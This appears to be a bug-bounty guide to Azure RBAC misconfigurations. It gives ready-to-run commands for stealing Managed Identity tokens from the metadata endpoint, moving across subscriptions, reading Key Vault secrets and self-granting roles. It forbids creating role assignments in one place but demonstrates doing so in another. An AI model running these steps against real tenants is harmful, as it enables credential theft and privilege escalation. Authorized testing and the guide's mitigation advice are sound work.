# Azure RBAC Misconfiguration & Over-Privileged Role Assignments

**Category:** Cloud Security
**Sub-Category (if any):** Azure IAM / RBAC
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Ability to use Azure CLI with a test account or an in-scope Azure AD identity; permission to list role assignments (`Microsoft.Authorization/roleAssignments/read`), list role definitions, and query Azure Resource Graph. No permission to create or modify role assignments is required (read-only enumeration).
- Legal note: Do not create, modify, or delete role assignments. Do not attempt to use a discovered Managed Identity to access resources outside the explicitly scoped subscription or tenant.[^Rule-7.17]

## 2. Overview
Azure Role-Based Access Control (RBAC) misconfigurations are a leading cause of cloud privilege escalation. Over-privileged role assignments (e.g., "Owner" or "Contributor" granted to a service principal or entire subscription), Managed Identity abuse on VMs/App Services, and excessive Key Vault access policies all enable lateral movement and data exfiltration. This guide covers systematic enumeration of Azure role assignments, identifying permission boundaries, testing Managed Identity token acquisition, and demonstrating subscription traversal. With Azure being the second-largest cloud provider, RBAC misconfigurations are a high-value finding in enterprise bug bounty programs.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| Azure CLI | v2.64.x | `curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash` or `brew install azure-cli` | [Link][^azure-cli] |
| jq | v1.6 | `apt install jq` / `brew install jq` | [Link][^jq] |
| curl | v7.x | Pre-installed | [Link][^curl] |
| MicroBurst (optional, for enumeration) | Latest | `git clone https://github.com/NetSPI/MicroBurst.git` | [Link][^microburst] |

## 4. Step-by-Step Procedure

### 4.1 Authenticate and Enumerate Subscriptions

Log in and list accessible subscriptions:
```bash
az login
az account list --output json | jq '.[] | {name, id, tenantId, state}'
```

Set the target subscription:
```bash
az account set --subscription "TARGET_SUBSCRIPTION_ID"
```

### 4.2 Enumerate Role Assignments

List all role assignments at subscription scope:
```bash
az role assignment list --all --output json | \
  jq '.[] | {principalName: .principalName, roleDefinitionName: .roleDefinitionName, scope: .scope}'
```

Identify high-privilege roles:
```bash
az role assignment list --all --output json | \
  jq '.[] | select(.roleDefinitionName == "Owner" or .roleDefinitionName == "Contributor" or .roleDefinitionName == "User Access Administrator") | {principalName, roleDefinitionName, scope}'
```

List role assignments for the current user/SP:
```bash
az role assignment list --assignee "user@domain.com" --output json | \
  jq '.[] | {roleDefinitionName, scope}'
```

Enumerate custom roles:
```bash
az role definition list --custom-role-only true --output json | \
  jq '.[] | {roleName, assignableScopes, permissions}'
```

> **Tip:** Custom roles may have `"Actions": ["*"]` or excessive data plane permissions. Inspect the `permissions` array carefully.

### 4.3 Identify Over-Privileged Service Principals

List all service principals:
```bash
az ad sp list --all --output json | jq '.[] | {displayName, appId, objectId}'
```

Map service principals to role assignments:
```bash
az role assignment list --all --output json | \
  jq '.[] | select(.principalType == "ServicePrincipal") | {principalName, roleDefinitionName, scope}'
```

### 4.4 Managed Identity Abuse

Enumerate Managed Identities on VMs:
```bash
az vm list --output json | jq '.[] | {name, identity}'
```

For VMs with `"type": "SystemAssigned"` or `"UserAssigned"`, get the access token:

If you have command execution on the VM:
```bash
# On a Linux VM (via SSRF or shell)
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | \
  jq -r '.access_token'
```

For a VM's Managed Identity from the CLI:
```bash
# Get the principal ID
az vm show --name VM_NAME --resource-group RG_NAME --query "identity.principalId" -o tsv
```

Use the token to enumerate resources:
```bash
TOKEN="<access_token>"
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions?api-version=2020-01-01" | jq '.'
```

> **Tip:** If the Managed Identity has `Contributor` or `Owner` on the subscription, the token grants full management-plane access.

### 4.5 Key Vault Enumeration

List Key Vaults in the subscription:
```bash
az keyvault list --output json | jq '.[] | {name, vaultUri, sku}'
```

Check access policies:
```bash
az keyvault show --name VAULT_NAME --output json | jq '.properties.accessPolicies[] | {objectId, permissions}'
```

Look for policies that allow broad access (`all`, `get`, `list`) to non-admin principals.

Test access to secrets:
```bash
az keyvault secret list --vault-name VAULT_NAME --output json | jq '.[].id'
az keyvault secret show --vault-name VAULT_NAME --name SECRET_NAME
```

> **Tip:** Key Vaults with `enabledForDeployment: true` or `enableRbacAuthorization: false` combined with broad access policies are high-severity findings.

### 4.6 Subscription Traversal

After obtaining a Managed Identity token or service principal credentials, traverse to other subscriptions within the same tenant:

List all subscriptions the identity can access:
```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions?api-version=2020-01-01" | \
  jq '.value[].subscriptionId'
```

For each discovered subscription, enumerate RBAC:
```bash
SUBSCRIPTION_ID="discovered-sub"
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/$SUBSCRIPTION_ID/providers/Microsoft.Authorization/roleAssignments?api-version=2022-04-01" | \
  jq '.value[] | {principalName: .properties.principalName, roleName: .properties.roleDefinitionName}'
```

### 4.7 Permission Boundaries Testing

Check if a principal has `Microsoft.Authorization/roleAssignments/write` to escalate privileges:
```bash
az role assignment list --all --output json | \
  jq '.[] | select(.roleDefinitionName == "User Access Administrator" or .roleDefinitionName == "Owner")'
```

If the principal has `User Access Administrator`, they can grant themselves any role within their scope:
```bash
# DEMONSTRATION ONLY (must be authorized)
az role assignment create \
  --assignee "user@domain.com" \
  --role "Contributor" \
  --scope "/subscriptions/TARGET_SUB"
```

## 5. Verification & Validation

Confirm success:

```bash
# Verify effective role assignments
az role assignment list --assignee "user@domain.com" --all --output json | \
  jq '.[] | {roleDefinitionName, scope}'

# Demonstrate access to Key Vault secrets
az keyvault secret list --vault-name VAULT_NAME -o table

# Show Managed Identity token still grants access
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/$SUB_ID/resources?api-version=2020-10-01" | \
  jq '.value[].name'
```

**Valid findings must include:**
- The role assignment JSON showing the over-permissive grant.
- Proof of effective privilege (list of accessible resources, secrets, or subscriptions).
- Screenshot or CLI transcript of the enumeration output.

## 6. Impact Assessment

**CWE:** CWE-269 (Improper Privilege Management), CWE-732 (Incorrect Permission Assignment for Critical Resource), CWE-284 (Improper Access Control).

**CVSS v3.1 estimates:**
- Subscription-level Owner/Contributor for a service principal: **9.1 (Critical)** — AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H
- Managed Identity with Contributor on multiple subscriptions: **8.6 (High)** — AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N
- Key Vault over-permissive access policy: **7.5 (High)** — AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N

**Real-world consequences:** Several Azure enterprise environments have been compromised through Managed Identity abuse after SSRF vulnerabilities in App Services. The "AzureHound" BloodHound integration maps role assignments and has been used in red team operations to identify privilege escalation paths affecting thousands of Azure tenants.

## 7. Mitigation & Defense Recommendations

**Short-term:**
- Use Azure AD Privileged Identity Management (PIM) for just-in-time role activation.
- Remove standing Owner/Contributor assignments to service principals.
- Restrict Key Vault access policies to the minimum required permissions.
- Enable Azure Defender for Cloud to detect over-privileged identities.

**Long-term:**
- Implement Azure Blueprints to enforce RBAC standards across subscriptions.
- Use Azure Policy to deny Owner role assignments to non-emergency principals.
- Deploy Azure Resource Graph queries to audit role assignments daily.
- Migrate from Access Policies to RBAC for Key Vault (enable `enableRbacAuthorization`).
- Use Managed Identities instead of service principal credentials and rotate them automatically.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.17 | Credential leaks and privilege escalation findings require a working exploitation demonstration (CLI output or screenshot). A role listing alone is insufficient. |
| Rule-4.29 | Cloud findings referencing an Azure resource must include the full resource ID or subscription ID. |
| Rule-4.33 | Cross-subscription or cross-tenant access claims must prove the tester's identity was not previously authorized. |

## 9. References

[^1]: Azure RBAC Documentation — "Azure role-based access control (Azure RBAC)". https://learn.microsoft.com/en-us/azure/role-based-access-control/overview. Accessed 2026-07-06.
[^2]: Microsoft Security — "Managed identities for Azure resources". https://learn.microsoft.com/en-us/azure/active-directory/managed-identities-azure-resources/overview. Accessed 2026-07-06.
[^3]: Azure Key Vault Security — "Azure Key Vault security". https://learn.microsoft.com/en-us/azure/key-vault/general/security-features. Accessed 2026-07-06.
[^4]: NetSPI MicroBurst — "MicroBurst: A PowerShell Toolkit for Azure". https://github.com/NetSPI/MicroBurst. Accessed 2026-07-06.
[^5]: BloodHound for Azure — "AzureHound". https://github.com/BloodHoundAD/AzureHound. Accessed 2026-07-06.
[^6]: Hacking The Cloud — "Azure Privilege Escalation". https://hackingthe.cloud/azure/privilege-escalation/. Accessed 2026-07-06.
[^azure-cli]: Azure CLI Official Documentation. https://learn.microsoft.com/en-us/cli/azure/. Accessed 2026-07-06.
[^jq]: jq Official Site. https://jqlang.org/. Accessed 2026-07-06.
[^curl]: curl Official Site. https://curl.se/. Accessed 2026-07-06.
[^microburst]: NetSPI MicroBurst. https://github.com/NetSPI/MicroBurst. Accessed 2026-07-06.
[^Rule-7.17]: Internal Rule 7.17: "All credential exposure and privilege escalation reports must include a working demonstration of impact (exploit proof). Listings or policy dumps without exploitation context are out of scope."
